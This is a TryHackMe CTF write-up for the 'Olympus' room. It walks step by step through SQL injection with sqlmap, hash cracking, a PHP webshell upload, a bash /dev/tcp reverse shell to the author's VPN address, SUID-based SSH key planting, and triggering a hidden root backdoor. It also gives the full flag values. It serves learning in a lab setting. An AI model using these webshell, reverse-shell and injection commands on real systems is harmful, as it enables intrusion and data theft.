# Olympus — TryHackMe Writeup

**Challenge:** Olympus  
**Category:** Web  
**Difficulty:** Medium  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/olympusroom](https://tryhackme.com/room/olympusroom)  
**Target OS:** Linux (Ubuntu 20.04)  
**Writeup by:** zham

**Flags:**
- Flag 1: `flag{Sm4rt!_k33P_d1gGIng}`
- Flag 2: `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}`
- Flag 3: `flag{D4mN!_Y0u_G0T_m3_:)_}`
- Flag 4: `flag{Y0u_G0t_m3_g00d!}`

---

## Description

"My first CTF! Something seems off with the server."

A multi-stage challenge involving web enumeration, SQL injection, file upload exploitation, SUID binary abuse, and a hidden root backdoor. The goal is to find all 4 flags by chaining multiple vulnerabilities from the web layer all the way down to root.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `gobuster`, `sqlmap`, `curl`, `nc`, `john`, `ssh`, `ssh-keygen`

---

## Background Knowledge (Read This First!)

### What is SQL Injection?

SQL injection is a vulnerability where user input is inserted directly into a database query without being sanitized. An attacker can manipulate the query to return data they should not have access to — such as password hashes, flag values, or the contents of any other table in the database.

Tools like sqlmap automate this process. You point it at a vulnerable parameter, tell it which database and table you want, and it extracts the data automatically.

### What is a Webshell?

A webshell is a script — usually PHP — that you upload to a server through a file upload feature. Once uploaded, visiting the script in a browser lets you run system commands on the server. A basic PHP webshell looks like this:

```php
<?php system($_GET["cmd"]); ?>
```

You pass commands via the URL: `shell.php?cmd=id` runs the `id` command on the server.

### What is a SUID Binary?

SUID (Set User ID) is a Linux permission bit that makes a binary run as its owner rather than as the user who executes it. If a file is SUID and owned by zeus, anyone who runs it gets zeus's permissions for the duration of that execution — regardless of who they are. Custom SUID binaries are a common privilege escalation path in CTF challenges.

### What is a Reverse Shell?

A reverse shell is a connection where the target machine reaches out to your machine and gives you a command prompt. This bypasses firewalls because the connection is initiated outward from the server. You set up a listener on your machine first, then trigger a command on the server that connects back to you.

---

## Step 1: Scan the Target

I start with an nmap scan to see what is running:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nmap -sV -sC 10.48.131.34
```

**Result:**
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Did not follow redirect to http://olympus.thm
```

Port 80 redirects to `http://olympus.thm`, which means the server uses virtual hosting and the domain needs to be added to `/etc/hosts` before the site will load. Port 22 is SSH — I will need it later.

---

## Step 2: Add to /etc/hosts

I add the domain so my machine can resolve it:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "10.48.131.34 olympus.thm" | sudo tee -a /etc/hosts
```

Then I open the site in Firefox:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ firefox http://olympus.thm &
```

The page says "The website is still under development. The old version of the website is still accessible on this domain." That is a direct hint to look for the old site through enumeration.

---

## Step 3: Directory Enumeration

I run gobuster to find hidden paths:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ gobuster dir -u http://olympus.thm -w /usr/share/wordlists/dirb/common.txt
```

**Result:**
```
/~webmaster  (Status: 301)
/javascript  (Status: 301)
/phpmyadmin  (Status: 403)
/static      (Status: 301)
```

I find `/~webmaster` — this is an Apache userdir path that maps to `/home/webmaster/public_html/` on the server. This is the old site.

---

## Step 4: Explore Victor CMS

I navigate to `http://olympus.thm/~webmaster/`. It is running Victor CMS, a known vulnerable content management system. The page has blog posts, a sidebar login form, and a search box. The search box is the entry point I focus on.

---

## Step 5: SQL Injection — Enumerate Databases

I test the search box with sqlmap:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" --dbs --batch
```

**Result:**
```
[*] information_schema
[*] mysql
[*] olympus
[*] performance_schema
[*] phpmyadmin
[*] sys
```

The `search` POST parameter is injectable using boolean-based blind, error-based, time-based blind, and UNION query techniques. The `olympus` database is the target.

---

## Step 6: Dump Tables

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus --tables --batch
```

**Result:**
```
+------------+
| categories |
| chats      |
| comments   |
| flag       |
| posts      |
| users      |
+------------+
```

There is a `flag` table and a `users` table. Both are targets.

---

## Step 7: Get Flag 1

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T flag --dump --batch
```

**Result:**
```
+---------------------------+
| flag                      |
+---------------------------+
| flag{Sm4rt!_k33P_d1gGIng} |
+---------------------------+
```

**Flag 1: `flag{Sm4rt!_k33P_d1gGIng}`**

---

## Step 8: Dump Users Table

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T users --dump --batch
```

**Result:**
```
| prometheus | prometheus@olympus.thm  | $2y$10$YC6uoMwK9VpB5QL513vfLu1RV2sgBf01c0lzPHcz1qK2EArDvnj3C |
| root       | root@chat.olympus.thm   | $2y$10$lcs4XWc5yjVNsMb4CUBGJevEkIuWdZN3rsuKWHCc.FGtapBAfW.mK  |
| zeus       | zeus@chat.olympus.thm   | $2y$10$cpJKDXh2wlAI5KlCsUaLCOnf0g5fiG0QSUS53zp/r0HMtaj6rT4lC  |
```

I get three bcrypt hashes. More importantly, the email addresses reveal a subdomain I have not seen yet: `chat.olympus.thm`.

---

## Step 9: Add Chat Subdomain to /etc/hosts

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo "10.48.131.34 chat.olympus.thm" | sudo tee -a /etc/hosts
```

---

## Step 10: Crack Password Hashes

I save the hashes and run John against rockyou:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ echo '$2y$10$YC6uoMwK9VpB5QL513vfLu1RV2sgBf01c0lzPHcz1qK2EArDvnj3C' > hashes.txt
echo '$2y$10$cpJKDXh2wlAI5KlCsUaLCOnf0g5fiG0QSUS53zp/r0HMtaj6rT4lC' >> hashes.txt
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:**
```
prometheus : summertime
zeus       : snowflake
```

The root hash does not crack with rockyou.

---

## Step 11: Login to Chat App and Upload Webshell

I navigate to `http://chat.olympus.thm` and log in as prometheus with the password `summertime`. The chat shows a conversation between prometheus and zeus. One message says the IT guy uses a random filename function for uploads — but the original and randomized filenames are both stored in the `chats` database table, which I can already read via SQLi.

I first grab a session cookie with curl:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -c chat_cookies.txt -b chat_cookies.txt -X POST "http://chat.olympus.thm/login.php" \
  -d "username=prometheus&password=summertime" -L > /dev/null
```

Then I upload a PHP webshell using the `fileToUpload` field:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -c chat_cookies.txt -b chat_cookies.txt -X POST "http://chat.olympus.thm/home.php" \
  -F "msg=test" \
  -F "fileToUpload=@/dev/stdin;filename=shell.php;type=image/jpeg" \
  -F "submit=send" <<< '<?php system($_GET["cmd"]); ?>'
```

The response shows `Attached : shell.php` — the upload succeeded.

---

## Step 12: Find the Randomized Filename via SQLmap

The server renamed the file to a random hash. I dump the chats table to find the new name. I flush the sqlmap cache first to get fresh data:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ sqlmap -u "http://olympus.thm/~webmaster/search.php" --data="search=test&submit=" -D olympus -T chats --dump --batch --flush-session
```

**Result:**
```
| prometheus | Attached : shell.php | 2026-03-15 | aaa81d4b85dda883c84dd1113d6f8e5c.php |
```

The webshell is at `/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php`.

---

## Step 13: Confirm Remote Code Execution

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s "http://chat.olympus.thm/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php?cmd=id"
```

**Result:**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data),7777(web)
```

I have remote code execution as `www-data`.

---

## Step 14: Get a Reverse Shell

I start a netcat listener in one terminal:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nc -lvnp 4444
```

I get my VPN IP:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ip a | grep tun0
inet 192.168.250.115
```

Then I trigger the reverse shell:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s "http://chat.olympus.thm/uploads/aaa81d4b85dda883c84dd1113d6f8e5c.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.250.115/4444+0>%261'"
```

My listener catches the connection:

```
connect to [192.168.250.115] from (UNKNOWN) [10.48.131.34]
www-data@ip-10-48-131-34:/var/www/chat.olympus.thm/public_html/uploads$
```

I have a shell as www-data.

---

## Step 15: Get Flag 2

```
www-data@ip-10-48-131-34:$ cat /home/zeus/user.flag
flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}
```

**Flag 2: `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}`**

---

## Step 16: Find SUID Binaries

```
www-data@ip-10-48-131-34:$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/cputils
```

I check who owns it:

```
www-data@ip-10-48-131-34:$ ls -la /usr/bin/cputils
-rwsr-xr-x 1 zeus zeus 17728 Apr 18 2022 /usr/bin/cputils
```

`cputils` is a custom SUID binary owned by zeus. It copies a source file to a destination and runs as zeus regardless of who executes it. If I write my SSH public key to a location it can reach, I can copy it into zeus's `authorized_keys`.

---

## Step 17: Write SSH Key via cputils

I generate a key pair on my Kali machine:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh-keygen -t rsa -f /tmp/hacked -N ""
cat /tmp/hacked.pub
```

Back in the reverse shell, I first upgrade to a proper TTY so heredocs work:

```
www-data@ip-10-48-131-34:$ python3 -c 'import pty;pty.spawn("/bin/bash")'
```

I write the public key to a temp file, then use cputils to copy it to zeus's authorized_keys:

```
www-data@ip-10-48-131-34:$ echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQAB...(full key)...= zham@kali' > /tmp/authorized_keys

/usr/bin/cputils << 'EOF'
/tmp/authorized_keys
/home/zeus/.ssh/authorized_keys
EOF
```

**Result:**
```
File copied successfully.
```

Then from my Kali machine:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ ssh -i /tmp/hacked zeus@10.48.131.34
```

I am logged in as zeus.

---

## Step 18: Discover Hidden Root Backdoor

I list the web root as zeus:

```
zeus@ip-10-48-131-34:$ ls -la /var/www/html/
drwxrwx--x 2 root zeus 4096 Jul 15 2022 0aB44fdS3eDnLkpsz3deGv8TttR4sc
```

There is a hidden directory only accessible to zeus. I read the PHP file inside:

```
zeus@ip-10-48-131-34:$ cat /var/www/html/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php
```

It is a PHP reverse root shell backdoor. It requires a POST password `a7c5ffcf139742f52a5267c4a0674129` and accepts `?ip=` and `?port=` parameters. It executes `/lib/defended/libc.so.99` — a SUID root binary disguised as a shared library.

---

## Step 19: Trigger Root Shell

I start a listener on a new port:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nc -lvnp 5555
```

Then I trigger the backdoor:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -X POST "http://10.48.131.34/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php?ip=192.168.250.115&port=5555" \
  -d "password=a7c5ffcf139742f52a5267c4a0674129"
```

My listener catches a root shell:

```
connect to [192.168.250.115] from (UNKNOWN) [10.48.131.34]
uid=0(root) gid=0(root) groups=0(root)
```

---

## Step 20: Get Flag 3

Running `cat /root/root.flag` displays large ASCII art that buries the flag at the bottom. I use grep instead:

```
root@ip-10-48-131-34:# grep flag /root/root.flag
flag{D4mN!_Y0u_G0T_m3_:)_}
```

The root flag also contains a message: "PS: Prometheus left a hidden flag, try and find it! I recommend logging as root over SSH to look for it."

**Flag 3: `flag{D4mN!_Y0u_G0T_m3_:)_}`**

---

## Step 21: Get Flag 4 (Bonus)

I follow the hint and search `/etc/` for the flag format:

```
root@ip-10-48-131-34:# grep -r "flag{" /etc/ 2>/dev/null
/etc/ssl/private/.b0nus.fl4g:flag{Y0u_G0t_m3_g00d!}
```

The bonus flag is hidden in a dotfile inside `/etc/ssl/private/` — a directory only root can read.

**Flag 4: `flag{Y0u_G0t_m3_g00d!}`**

---

## Mistakes Made

### Ran first nmap scan without VPN connected
Without VPN, all 1000 ports showed as filtered with no response. I always verify the VPN is connected first with `ip a | grep tun0` before scanning.

### Forgot to add chat.olympus.thm to /etc/hosts
After finding the subdomain in the users table, Firefox showed "Server Not Found". I need to add discovered subdomains to `/etc/hosts` immediately whenever I find them.

### Used wrong field name for the chat file upload
My first upload attempts used `-F "image=..."` and `-F "file=..."` — both failed silently with no error. I inspected the page HTML and found the correct field name is `fileToUpload`.

### sqlmap returned cached results after uploading the shell
The first `--dump` of the chats table only showed three old entries and did not include my uploaded shell. Adding `--flush-session` forced sqlmap to re-fetch live data and the new entry appeared.

### cputils heredoc failed in the raw netcat shell
Running `/usr/bin/cputils << 'EOF'` in the raw nc shell failed because there was no proper TTY. After upgrading with `python3 -c 'import pty;pty.spawn("/bin/bash")'` the heredoc worked correctly.

### Flag 3 was cut off in the terminal
Running `cat /root/root.flag` displayed large ASCII art that pushed the flag text off the visible area. I used `grep flag /root/root.flag` to extract only the flag line cleanly.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag 1 | `olympus.flag` table via SQL injection | `flag{Sm4rt!_k33P_d1gGIng}` |
| Flag 2 | `/home/zeus/user.flag` via RCE webshell | `flag{Y0u_G0t_TH3_l1ghtN1nG_P0w3R}` |
| Flag 3 | `/root/root.flag` via root backdoor | `flag{D4mN!_Y0u_G0T_m3_:)_}` |
| Flag 4 | `/etc/ssl/private/.b0nus.fl4g` | `flag{Y0u_G0t_m3_g00d!}` |

---

## Attack Chain Summary

```
nmap → port 80 redirects to olympus.thm
   |
/etc/hosts → add olympus.thm
   |
gobuster → /~webmaster/ (Victor CMS old site)
   |
sqlmap search.php → olympus.flag table → Flag 1
   |
sqlmap users table → 3 bcrypt hashes + chat.olympus.thm subdomain
   |
/etc/hosts → add chat.olympus.thm
   |
john → crack prometheus hash → summertime
   |
login to chat.olympus.thm → upload shell.php via fileToUpload field
   |
sqlmap chats table (--flush-session) → randomized filename aaa81d...php
   |
curl webshell → RCE as www-data
   |
reverse shell (nc -lvnp 4444) → www-data shell
   |
/home/zeus/user.flag → Flag 2
   |
find SUID → /usr/bin/cputils (owned by zeus)
   |
cputils → copy SSH pubkey → /home/zeus/.ssh/authorized_keys
   |
ssh -i /tmp/hacked zeus@target → zeus shell
   |
ls /var/www/html/ → hidden directory 0aB44fdS3eDnLkpsz3deGv8TttR4sc
   |
VIGQFQFMYOST.php → PHP root backdoor with POST password
   |
curl POST backdoor → nc -lvnp 5555 → root shell
   |
grep flag /root/root.flag → Flag 3
   |
grep -r "flag{" /etc/ → /etc/ssl/private/.b0nus.fl4g → Flag 4
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `gobuster` | Directory enumeration to find /~webmaster/ |
| `sqlmap` | SQL injection to dump database and find flags |
| `john` | Crack bcrypt password hashes |
| `curl` | Upload webshell, trigger backdoor, interact with chat API |
| `nc` | Reverse shell listener |
| `ssh-keygen` | Generate SSH key pair for zeus access |
| `ssh` | Remote shell access as zeus |

---

## Key Takeaways

1. **Always check page hints** — the main page said "old version still accessible" which led directly to `/~webmaster/`
2. **~username paths in Apache** — the userdir module maps `/~user/` to `/home/user/public_html/` on the server
3. **Email domains reveal subdomains** — `root@chat.olympus.thm` in the users table exposed the chat subdomain
4. **Random filenames do not protect uploads** — if you have database read access, you can always recover the randomized filename
5. **Custom SUID binaries are privesc gold** — `cputils` was SUID as zeus and let me place my SSH key in his home directory
6. **Hidden web directories may contain backdoors** — always enumerate web roots thoroughly after getting a shell
7. **Raw nc shells have no TTY** — upgrade with `python3 -c 'import pty;pty.spawn("/bin/bash")'` before using heredocs or interactive commands
8. **Use grep to extract flags cleanly** — `grep flag /root/root.flag` avoids the flag being buried inside large ASCII art output
9. **Bonus flags hide in root-only locations** — always `grep -r "flag{" /etc/` and `/root/` as root to find hidden extras
